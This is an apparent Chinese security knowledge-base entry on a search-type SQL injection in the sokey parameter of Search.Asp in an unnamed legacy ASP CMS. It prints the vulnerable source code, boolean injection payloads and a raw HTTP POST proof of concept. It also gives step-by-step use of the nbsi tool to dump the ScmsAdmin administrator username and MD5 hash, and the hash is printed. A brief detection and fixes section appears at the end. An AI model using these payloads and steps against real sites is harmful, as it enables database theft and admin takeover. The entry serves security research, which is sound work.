---
id: web-generic-sqli-asp-cms-search-sokey-post-like-injection
title: 某 ASP 商业 CMS Search.Asp 的 sokey 搜索型 SQL 注入：request.form 取值直拼 LIKE '%...%'，页面搜索框手工可验布尔真假、GET 扫描无数据，需 POST 才跑得出 ScmsAdmin 管理员哈希
type: scenario
domain: web
path: web/generic/sqli
technique: asp-cms-search-sokey-post-like-injection
tags:
- sqli
- asp
- search-like
- post
- cms
- mssql
- access
- nbsi
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-21'
updated: '2026-12-21'
verification:
  verified_by: verifier-V1474
  verified_at: '2026-12-21T15:02:52+08:00'
  notes: 已对照原文与图12核对：Search.Asp 的 SoKey=trim(request("sokey")) 未经滤拼进 select * from [info] where ...Name like %...%（搜索型注入）；手工在页面搜索框用 33% and 1=1 and %= 有结果、1=2 无结果，扫描器 GET 模式无数据，作者据 Post 结果推断实际取 request.form("sokey")，改 POST 后 nbsi 猜出 ScmsAdmin 表 username/password 及哈希 fead0df1fe60103eaba454dd0a7e0842，均与原文/图12 一致；已修正原标题与正文中把手工测试写成 GET 的表述（手工为搜索框表单提交，GET 扫描无数据）。原文为某 ASP CMS 未给产品名/版本，affected_versions 未设；dedup 仅自匹配，相关候选非同链。未验证点：PoC 未执行。
url: /docs/web/generic/sqli/web-generic-sqli-asp-cms-search-sokey-post-like-injection/
draft: false
kb_aliases:
- 某 ASP CMS Search.Asp SQL 注入
- sokey 搜索型注入
- SoKey request.form 注入
- LIKE 模糊查询搜索型注入
- nbsi POST 模式 注入 ScmsAdmin
---

## 一句话结论

某老式 ASP 商业 CMS 的 `Search.Asp` 把 `sokey` 未经任何过滤拼进 `Name like '%<SoKey>%'` 搜索语句（`SoKey=trim(request("sokey"))`）；在页面搜索框提交 `33%' and 1=1 and '%'='` / `1=2` 可确认搜索型注入。目标实际以 POST 表单取值（`request.form("sokey")`），扫描器用 GET 模式跑不出数据，改 POST 后 nbsi 猜解出 `ScmsAdmin` 表的 `username`/`password`，拿到管理员 MD5 哈希。

## 原理

- **源码形态**（原文某 ASP CMS 的 `Search.Asp`）：

  ```vb
  SoKey=trim(request("sokey"))
  page=request.QueryString("page")
  ...
  else
     filename="Search.Asp?sokey="&SoKey
  end if
  sql="select * from [info] where "&LanguageSet&"Name like'%"&SoKey&"%' order by id desc;"
  ```

  `SoKey` 未做任何过滤就进入 `LIKE '%...%'` 的字符串中，是典型"搜索型注入"。
- **为什么 `33%` 开头**：模板是 `like '%<SoKey>%'`。要让原查询先匹配到记录，payload 需以 `33%` 这类通配前缀开头，然后用 `'` 闭合前缀字符串：`33%' and 1=1 and '%'='` 拼成 `like'%33%' and 1=1 and '%'='%'`——恒真返回结果；`1=2` 时无结果，确认注入成立。
- **手工搜索框可见、GET 扫描跑不出 → 改 POST**：原文代码写作 `request("sokey")`，但扫描器用 GET 模式始终无数据；在页面搜索框（表单提交）手工输入 `33%' and 1=1 and '%'='` 有结果、`1=2` 无结果，作者据此推断实际代码为 `request.form("sokey")`（POST 提交）。把工具改成 POST 提交后立刻注出数据（原文图 12）。
- **表结构已知**：老 CMS 的库表可复用：管理员表 `ScmsAdmin`，字段 `username`、`password`（MD5，原文得到 `fead0df1fe60103eaba454dd0a7e0842`，未能破解）。
- **危害**：可读全库（管理员哈希、用户数据），配合找回/碰撞或弱口令可进后台。

## 触发条件

- 目标为该 ASP CMS 的 `Search.Asp`，`sokey` 参数直拼 `LIKE` 子句，未参数化、未过滤引号。
- 注入需以 `%` 前缀保证 `LIKE` 匹配，且可用 `and`/`and 1=2` 等布尔条件。
- 若仅 POST 可用，工具需以 POST 表单方式提交 `sokey`。

## 利用步骤

1. 访问 `Search.Asp` 搜索框，手工提交 `33%' and 1=1 and '%'='` 有结果、`33%' and 1=2 and '%'='` 无结果，确认注入。
2. 若 GET 参数无数据，改用 POST 表单提交同一 `sokey`（原文推断代码为 `request.form("sokey")`）。
3. 用 nbsi 类工具选"搜索型"、POST 模式、关键字前缀 `33`，猜解表名 `ScmsAdmin`、列 `username`/`password`。
4. 取得管理员 MD5 哈希后离线破解；或换用其它表（`[info]` 等）拖库。

## PoC

```http
POST /Search.Asp HTTP/1.1
Host: <target>
Content-Type: application/x-www-form-urlencoded

sokey=33%25%27+and+1%3D1+and+%27%25%27%3D%27&page=1
```

解码后 `sokey=33%' and 1=1 and '%'='`（真）/ `sokey=33%' and 1=2 and '%'='`（假）。

原文 nbsi 结果（图 12）：表 `ScmsAdmin` → 列 `username`、`password` → 记录 `admin` / `fead0df1fe60103eaba454dd0a7e0842`。

## 变体与关联

- 同 CMS 的其它 `request("...")` 直拼参数（列表、搜索、分页）可能同类注入；老 ASP CMS 的表名/字段名固定（`ScmsAdmin.username/password`），可直接按已知结构猜解。
- 关联：[[web-generic-sqli-aspnet-exedataset-search-orderdetail-concat]]（同为搜索/筛选参数拼接）、[[web-generic-sqli-search-union-time-blind-credential-dump]]（搜索框注入拖出明文/哈希口令的通用路径）。
- 边界：`LanguageSet` 为 CMS 全局变量（字段前缀/空串）；若站启用 WAF 或对 `%`/引号过滤则该 payload 失效，需改用宽字节/注释等变体。

## 检测与防御

- 修复：搜索参数一律参数化查询，或至少 `replace(sokey,"'","''")` 并限制长度；`LIKE` 通配符 `%`/`_` 需转义。
- 检测：Web 日志中 `sokey` 含 `%'`、`and`、`1=1`、`'%'='` 等特征；对搜索接口做布尔/时间盲注自检。
- 加固：数据库账号最小权限；错误页不回显 SQL 结构；对老 ASP CMS 及时替换或下线。
